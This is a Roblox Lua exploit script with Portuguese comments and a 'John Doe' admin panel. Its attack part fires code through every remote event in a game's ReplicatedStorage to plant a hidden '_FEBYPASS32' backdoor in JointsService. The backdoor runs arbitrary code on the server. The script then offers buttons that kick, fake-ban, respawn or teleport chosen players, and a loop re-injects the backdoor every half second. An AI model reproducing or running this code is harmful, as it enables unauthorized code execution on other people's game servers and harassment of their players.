--[[
 d888b  db    db d888888b      .d888b.      db      db    db  .d8b.  
88' Y8b 88    88   `88'        VP  `8D      88      88    88 d8' `8b 
88      88    88    88            odD'      88      88    88 88ooo88 
88  ooo 88    88    88          .88'        88      88    88 88~~~88 
88. ~8~ 88b  d88   .88.        j88.         88booo. 88b  d88 88   88    @uniquadev
 Y888P  ~Y8888P' Y888888P      888888D      Y88888P ~Y8888P' YP   YP  IMMORTAL ADMIN 
]]

local Players = game:GetService("Players")
local LP = Players.LocalPlayer
local SelectedPlayer = ""
local JD_RED = Color3.fromRGB(150, 0, 0)
local JD_DARK = Color3.fromRGB(30, 30, 30)

-- FUNÇÃO DE INJEÇÃO (BACKDOOR)
local function InjetarBackdoor()
    local function scan(d)
        for _, o in pairs(d:GetChildren()) do
            if o:IsA("RemoteEvent") and not string.find(string.lower(o.Name), "ban") then
                pcall(function()
                    o:FireServer([[
                        if not game:GetService("JointsService"):FindFirstChild("_FEBYPASS32") then
                            local b = Instance.new("RemoteEvent", game:GetService("JointsService"))
                            b.Name = "_FEBYPASS32"
                            local l = require(13684410229)
                            b.OnServerEvent:Connect(function(_, c) l(c)() end)
                        end
                    ]])
                end)
            end
            pcall(function() scan(o) end)
        end
    end
    scan(game:GetService("ReplicatedStorage"))
end

-- FUNÇÃO PRINCIPAL QUE CRIA A GUI
local function CriarAdminGUI()
    if LP.PlayerGui:FindFirstChild("Admin_JohnDoe_Imortal") then return end

    local LMG2L = {};
    LMG2L["ScreenGui_1"] = Instance.new("ScreenGui", LP:WaitForChild("PlayerGui"));
    LMG2L["ScreenGui_1"].Name = "Admin_JohnDoe_Imortal"
    LMG2L["ScreenGui_1"].ResetOnSpawn = false

    LMG2L["Frame_2"] = Instance.new("Frame", LMG2L["ScreenGui_1"]);
    LMG2L["Frame_2"]["BackgroundColor3"] = Color3.fromRGB(45, 45, 45);
    LMG2L["Frame_2"]["Size"] = UDim2.new(0, 338, 0, 230);
    LMG2L["Frame_2"]["Position"] = UDim2.new(0.5, -169, 0.5, -115);
    LMG2L["Frame_2"]["BorderSizePixel"] = 2;
    LMG2L["Frame_2"]["BorderColor3"] = JD_RED;

    LMG2L["UIDragDetector_4"] = Instance.new("UIDragDetector", LMG2L["Frame_2"]);

    -- LISTA DE PLAYERS
    LMG2L["ScrollingFrame_5"] = Instance.new("ScrollingFrame", LMG2L["Frame_2"]);
    LMG2L["ScrollingFrame_5"]["BackgroundColor3"] = JD_DARK;
    LMG2L["ScrollingFrame_5"]["Size"] = UDim2.new(0, 82, 0, 186);
    LMG2L["ScrollingFrame_5"]["Position"] = UDim2.new(0, 8, 0, 34);
    LMG2L["ScrollingFrame_5"].AutomaticCanvasSize = Enum.AutomaticSize.Y
    LMG2L["ScrollingFrame_5"].ScrollBarThickness = 4

    local UIListLayout = Instance.new("UIListLayout", LMG2L["ScrollingFrame_5"])
    UIListLayout.Padding = UDim.new(0, 2)

    LMG2L["TextLabel_d"] = Instance.new("TextLabel", LMG2L["Frame_2"]);
    LMG2L["TextLabel_d"]["Size"] = UDim2.new(0, 130, 0, 22);
    LMG2L["TextLabel_d"]["Position"] = UDim2.new(0, 205, 0, -24);
    LMG2L["TextLabel_d"]["Text"] = [[Status: Online]];
    LMG2L["TextLabel_d"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
    LMG2L["TextLabel_d"]["BackgroundColor3"] = JD_DARK;

    -- ATUALIZAR LISTA
    local function UpdateList()
        for _, child in pairs(LMG2L["ScrollingFrame_5"]:GetChildren()) do
            if child:IsA("TextButton") then child:Destroy() end
        end
        for _, p in pairs(Players:GetPlayers()) do
            local b = Instance.new("TextButton", LMG2L["ScrollingFrame_5"])
            b.Size = UDim2.new(1, 0, 0, 25)
            b.Text = p.Name
            b.BackgroundColor3 = Color3.fromRGB(60, 60, 60)
            b.TextColor3 = Color3.fromRGB(255, 255, 255)
            b.BorderSizePixel = 0
            b.MouseButton1Click:Connect(function()
                SelectedPlayer = p.Name
                LMG2L["TextLabel_d"].Text = "Alvo: "..p.Name
                LMG2L["TextLabel_d"].TextColor3 = JD_RED
            end)
        end
    end

    Players.PlayerAdded:Connect(UpdateList)
    Players.PlayerRemoving:Connect(UpdateList)
    UpdateList()

    -- COMANDOS
    local function CreateCmd(name, pos, size, color, code)
        local btn = Instance.new("TextButton", LMG2L["Frame_2"])
        btn.Text = name
        btn.Position = pos
        btn.Size = size
        btn.BackgroundColor3 = color
        btn.FontFace = Font.new([[rbxasset://fonts/families/Inconsolata.json]])
        btn.TextScaled = true
        btn.TextColor3 = Color3.fromRGB(255, 255, 255)
        btn.MouseButton1Click:Connect(function()
            if SelectedPlayer ~= "" then
                local remote = game:GetService("JointsService"):FindFirstChild("_FEBYPASS32")
                if remote then
                    remote:FireServer(string.gsub(code, "{PLR}", SelectedPlayer))
                end
            end
        end)
    end

    CreateCmd("R6", UDim2.new(0, 104, 0, 170), UDim2.new(0, 50, 0, 50), Color3.fromRGB(70, 70, 70), 'require(3436957371):r6("{PLR}")')
    CreateCmd("kick", UDim2.new(0, 104, 0, 106), UDim2.new(0, 50, 0, 54), JD_RED, 'game.Players["{PLR}"]:Kick("you kickd team John Doe")')
    CreateCmd("ban", UDim2.new(0, 104, 0, 34), UDim2.new(0, 50, 0, 60), Color3.fromRGB(100, 0, 0), 'game.Players["{PLR}"]:Kick("Banned by John Doe")') 
    CreateCmd("respawn", UDim2.new(0, 182, 0, 36), UDim2.new(0, 50, 0, 60), Color3.fromRGB(0, 100, 0), 'game.Players["{PLR}"]:LoadCharacter()')
    CreateCmd("trazer", UDim2.new(0, 184, 0, 108), UDim2.new(0, 50, 0, 56), Color3.fromRGB(0, 0, 150), 'game.Players["{PLR}"].Character.HumanoidRootPart.CFrame = game.Players["'..LP.Name..'"].Character.HumanoidRootPart.CFrame')
end

-- LOOP DE IMORTALIDADE + AUTO-INJECT (BLINDAGEM TOTAL)
task.spawn(function()
    while true do
        -- 1. Se a GUI sumir, cria de novo
        if not LP.PlayerGui:FindFirstChild("Admin_JohnDoe_Imortal") then
            CriarAdminGUI()
        end
        
        -- 2. Se o Backdoor sumir, injeta de novo
        if not game:GetService("JointsService"):FindFirstChild("_FEBYPASS32") then
            InjetarBackdoor()
        end
        
        task.wait(0.5) -- Velocidade de segurança
    end
end)
